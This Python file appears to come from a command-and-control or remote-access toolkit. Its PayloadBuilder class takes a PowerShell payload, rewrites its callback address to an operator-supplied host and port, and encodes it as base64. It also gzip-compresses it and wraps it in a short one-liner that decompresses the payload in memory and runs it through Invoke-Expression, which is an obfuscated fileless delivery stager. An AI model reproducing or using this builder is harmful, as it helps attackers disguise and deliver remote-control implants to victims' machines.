import os
import base64
import gzip
from pathlib import Path
from settings import Settings


class PayloadBuilder:
    """
    Builder class for customizing and generating payloads
    """

    def __init__(self, base_path=None):
        if base_path is None:
            # root dir
            self.base_path = Path(
                os.path.dirname(
                    os.path.dirname(os.path.dirname(os.path.dirname(__file__)))
                )
            )
        else:
            self.base_path = Path(base_path)

        # path to the main payload
        self.main_payload_path = self.base_path / "payload" / "main.ps1"

    def read_base_payload(self):
        """
        Read the base payload file
        """
        try:
            with open(self.main_payload_path, "r") as file:
                return file.read()
        except Exception as e:
            raise Exception(f"Failed to read base payload: {str(e)}")

    def build_custom_payload(self, hostname_port):
        """
        Build a customized payload with the specified hostname:port

        Args:
            hostname_port (str): The hostname:port to use in the payload

        Returns:
            str: The customized payload code
        """
        try:
            payload_content = self.read_base_payload()

            modified_payload = payload_content.replace(
                '$global:ip_port = "127.0.0.1:5000"',
                f'$global:ip_port = "{hostname_port}"',
            )
            if modified_payload == payload_content:
                modified_payload = payload_content.replace(
                    '$p="127.0.0.1:5000"', f'$p="{hostname_port}"'
                )

            if Settings.debug:
                modified_payload = modified_payload.replace(
                    "https://$global:ip_port", "http://$global:ip_port"
                )

            return modified_payload
        except Exception as e:
            raise Exception(f"Failed to build custom payload: {str(e)}")

    def get_payload_as_base64(self, hostname_port):
        """
        Get the customized payload encoded as Base64 (UTF-16LE)

        Args:
            hostname_port (str): The hostname:port to use in the payload

        Returns:
            str: Base64-encoded payload in UTF-16LE
        """
        payload = self.build_custom_payload(hostname_port)
        return base64.b64encode(payload.encode("utf-16le")).decode("utf-8")

    def get_compressed_base64(self, hostname_port):
        """Return gzip compressed + base64 (UTF-8) version of customized payload.

        This is used for producing a smaller over-the-wire or copy/paste friendly
        representation. Gzip usually beats Zip for a single text file and is
        directly consumable from PowerShell via .NET IO.Compression classes.
        """
        raw = self.build_custom_payload(hostname_port)
        compressed = gzip.compress(raw.encode("utf-8"), mtime=0)
        return base64.b64encode(compressed).decode("utf-8")

    def get_wrapper_for_compressed(self, hostname_port):
        """Return a minimal PowerShell one-liner wrapper that will:

        1. Decode the Base64 string holding the gzip payload
        2. Decompress it in-memory
        3. Execute it via Invoke-Expression

        The wrapper intentionally uses short variable names to minimize size.
        """
        b64 = self.get_compressed_base64(hostname_port)
        wrapper = (
            f'$a="{b64}";$m=New-Object IO.MemoryStream(,[Convert]::FromBase64String($a));'
            f"$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);"
            f"$r=New-Object IO.StreamReader($g);IEX $r.ReadToEnd()"
        )
        return wrapper, b64

    def get_size_stats(self, hostname_port):
        """Return dictionary of size statistics for different representations.

        Metrics provided (characters or bytes as noted):
            raw_chars
            raw_bytes_utf8
            utf16le_base64_chars
            gzip_bytes
            gzip_base64_chars
            wrapper_chars
            gzip_ratio_vs_raw (compressed_bytes/raw_bytes)
            size_reduction_percent (percent saved vs raw utf-8 bytes)
        """
        payload = self.build_custom_payload(hostname_port)
        raw_utf8 = payload.encode("utf-8")
        utf16le_b64 = self.get_payload_as_base64(hostname_port)
        wrapper, compressed_b64 = self.get_wrapper_for_compressed(hostname_port)
        import gzip

        compressed_bytes = gzip.compress(payload.encode("utf-8"), mtime=0)
        raw_len = len(raw_utf8) or 1  # avoid div/0
        ratio = len(compressed_bytes) / raw_len
        return {
            "raw_chars": len(payload),
            "raw_bytes_utf8": raw_len,
            "utf16le_base64_chars": len(utf16le_b64),
            "gzip_bytes": len(compressed_bytes),
            "gzip_base64_chars": len(compressed_b64),
            "wrapper_chars": len(wrapper),
            "gzip_ratio_vs_raw": round(ratio, 3),
            "size_reduction_percent": round(100 * (1 - ratio), 1),
        }

    def save_custom_payload(self, hostname_port, output_path=None):
        """
        Save the customized payload to a file

        Args:
            hostname_port (str): The hostname:port to use in the payload
            output_path (str, optional): Path to save the file. If None, a default path is used.

        Returns:
            str: Path to the saved file
        """
        payload = self.build_custom_payload(hostname_port)

        if output_path is None:
            output_path = self.base_path / "payload" / "generated" / f"out.ps1"

            os.makedirs(os.path.dirname(output_path), exist_ok=True)

        with open(output_path, "w") as file:
            file.write(payload)

        return str(output_path)

    def save_compressed_wrapper(self, hostname_port, output_path=None):
        """Save the compressed wrapper script (single line) to a file."""
        wrapper, _ = self.get_wrapper_for_compressed(hostname_port)

        if output_path is None:
            output_path = self.base_path / "payload" / "generated" / "wrapper.ps1"
            os.makedirs(os.path.dirname(output_path), exist_ok=True)

        with open(output_path, "w") as f:
            f.write(wrapper)
        return str(output_path)
